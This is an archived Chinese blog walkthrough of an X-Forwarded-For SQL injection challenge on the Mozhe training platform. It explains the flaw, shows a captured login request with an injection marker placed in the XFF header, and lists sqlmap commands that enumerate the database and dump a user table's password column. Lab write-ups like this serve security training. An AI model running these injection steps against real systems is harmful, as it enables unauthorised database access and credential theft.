---
title: 墨者 – X-Forwarded-For注入漏洞实战
author: blog
blog_name: Sw'Blog
blog_url: https://blog.shangwendada.top/
source_url: https://blog.shangwendada.top/index.php/2023/07/31/%E5%A2%A8%E8%80%85-x-forwarded-for%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E%E5%AE%9E%E6%88%98
published_at: '2023-07-31'
archived_at: '2027-01-02'
category: 01-web-security
tags: []
summary: 墨者 – X-Forwarded-For注入漏洞实战 XFF漏洞简介 X-Forwarded-Fo…
license: 版权归原作者所有
content_hash: sha256:f12ef5157607feeb2b1cae393fa5bcbcf70d243b0eed3e976ceda4bb23396c7b
---

> **原文标题**：墨者 – X-Forwarded-For注入漏洞实战
> **作者 / 博客**：blog（[Sw'Blog](https://blog.shangwendada.top/)）
> **原文链接**：<https://blog.shangwendada.top/index.php/2023/07/31/%E5%A2%A8%E8%80%85-x-forwarded-for%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E%E5%AE%9E%E6%88%98>
> **发布日期**：2023-07-31 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## XFF漏洞简介

X-Forwarded-For：简称XFF头，代表了HTTP的请求端真实的IP。它被认为是客户端通过HTTP代理或者负载均衡器连接到web服务端获取源ip地址的一个标准（通常一些网站的防注入功能会记录请求端真实IP地址并写入数据库或某文件[通过修改XXF头可以实现伪造IP]）。

XFF，是X-Forwarded-for的缩写，属于SQL注入的一种，该注入原理是通过修改X-Forwarded-for头对带入系统的dns进行sql注入，达到欺骗服务器执行恶意的SQL命令的效果，从而可以得到网站的数据库内容。

## 实战

首先进入环境

![file](./images/01.webp)

是一个后台管理的登陆页面，挂上bp代理后点击随便输入密码点击登陆查看响应包。

![file](./images/02.webp)

发现响应的内容中存在我们的ip地址，之前提到过XXF的特性，因此我们考虑XXF注入。

为了测试,我们构造一个带有XXF的相应包

将请求包线发送到repeater窗口

![file](./images/03.webp)

添加X-Forwarded-For:0.0.0.0查看回显

![file](./images/04.webp)

确定是XFF.
将请求包复制下来

```
POST /index.php HTTP/1.1
Host: 124.70.64.48:40967
Content-Length: 29
Cache-Control: max-age=0
Upgrade-Insecure-Requests: 1
Origin: http://124.70.64.48:40967
Content-Type: application/x-www-form-urlencoded
X-Forwarded-For:*
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/113.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Referer: http://124.70.64.48:40967/
Accept-Encoding: gzip, deflate
Accept-Language: zh-CN,zh;q=0.9
Connection: close

username=admin&password=admin
```

然后使用sqlmap

爆破数据库名

```
python .\sqlmap.py -r .\xxx.txt --dbs --batch
```

![file](./images/05.webp)

爆破表名

```
python .\sqlmap.py -r .\xxx.txt -D webcalendar --tables --batch
```

![file](./images/06.webp)

爆破列名

```
python .\sqlmap.py -r .\xxx.txt -D webcalendar -T user --columns --batch
```

![file](./images/07.webp)

提取数据

```
python .\sqlmap.py -r .\xxx.txt -D webcalendar -T user -C password --dump --batch
```

![file](./images/08.webp)
